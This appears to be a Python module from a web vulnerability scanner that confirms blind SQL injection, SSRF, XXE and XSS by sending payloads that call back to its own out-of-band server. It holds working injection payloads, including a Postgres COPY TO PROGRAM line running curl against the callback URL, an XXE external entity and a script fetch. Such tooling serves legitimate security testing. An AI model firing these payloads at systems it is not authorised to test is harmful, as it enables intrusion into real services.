"""
OOB Client — sends payloads that trigger a callback to OOB Server.

Used for:
    - Blind SQLi (LOAD_FILE / xp_dirtree / UTL_HTTP / etc.)
    - Blind SSRF (server fetches attacker URL)
    - Blind XXE (external entity fetches attacker URL)
    - Blind XSS (browser fetches attacker URL)
"""

import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from .oob_server import OOBServer


# ---------- helpers ---------------------------------------------------
def _get_param_url(url: str, param: str, value: str) -> str:
    parsed = urlparse(url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [value]
    return urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))


def _send(url: str, timeout: int = 15):
    from .request_helper import send_request
    response, _elapsed, _error = send_request("GET", url, timeout=timeout)
    return response


# ---------- OOB payloads per injection type ---------------------------
OOB_PAYLOADS = {
    "sqli_mysql": "'; SELECT LOAD_FILE(CONCAT('\\\\\\\\', '{cb_host}', '\\\\x'));--",
    "sqli_mssql": "'; EXEC master..xp_dirtree '\\\\{cb_host}\\x';--",
    "sqli_postgres": "'; COPY (SELECT '') TO PROGRAM 'curl {cb_url}';--",
    "sqli_oracle": "'; SELECT UTL_HTTP.REQUEST('{cb_url}') FROM dual;--",
    "ssrf": "{cb_url}",
    "xxe": '<?xml version="1.0"?>'
           '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{cb_url}">]>'
           '<foo>&xxe;</foo>',
    "xss": "<script>fetch('{cb_url}')</script>",
}


def oob_payload(kind: str, cb_url: str, cb_host: str) -> str:
    """Get a specific OOB payload template filled in with callback info."""
    template = OOB_PAYLOADS.get(kind)
    if template is None:
        raise ValueError(f"unknown OOB kind: {kind}")
    return template.format(cb_url=cb_url, cb_host=cb_host)


# ---------- main OOB confirm ------------------------------------------
def confirm_oob(url: str, param: str,
                kinds: list = None,
                timeout: float = 10.0,
                port: int = 8888) -> dict:
    """Try each OOB payload kind and wait for a callback.

    Returns:
        {
            "confirmed": bool,
            "kind": str,           # which payload triggered
            "callback": dict,      # callback details
            "elapsed": float,
        }
    """
    if kinds is None:
        kinds = ["ssrf", "xss", "sqli_mysql", "sqli_mssql"]

    srv = OOBServer(port=port)
    srv.start()

    try:
        t0 = time.monotonic()

        for kind in kinds:
            cb_url = srv.callback_url(f"oob-{kind}")
            cb_host = f"{srv.host}:{srv.port}"
            payload = oob_payload(kind, cb_url, cb_host)

            test_url = _get_param_url(url, param, payload)
            _send(test_url)

            # wait for callback
            if srv.wait_for_callback(timeout=timeout, min_count=1):
                elapsed = round(time.monotonic() - t0, 2)
                return {
                    "confirmed": True,
                    "kind": kind,
                    "callback": srv.callbacks()[0],
                    "elapsed": elapsed,
                }

            # clear before next kind
            srv.clear()

        return {
            "confirmed": False,
            "kind": None,
            "callback": None,
            "elapsed": round(time.monotonic() - t0, 2),
        }
    finally:
        srv.stop()


# ---------- CLI self-test ---------------------------------------------
if __name__ == "__main__":
    import sys
    if len(sys.argv) < 3:
        print('usage: python -m core.oob_client "<url>" <param>')
        print('example: python -m core.oob_client '
              '"http://localhost:3000/rest/products/search?q=test" q')
        sys.exit(1)

    target = sys.argv[1]
    p = sys.argv[2]
    print(f"OOB confirm on: {target}")
    print(f"Parameter: {p}\n")

    r = confirm_oob(target, p, timeout=8.0)
    if r["confirmed"]:
        print(f"✅ CALLBACK RECEIVED  (kind={r['kind']})")
        print(f"   callback: {r['callback']['method']} {r['callback']['path']}")
        print(f"   from:     {r['callback']['client']}")
        print(f"   elapsed:  {r['elapsed']}s")
    else:
        print(f"❌ no callback received")
        print(f"   elapsed:  {r['elapsed']}s")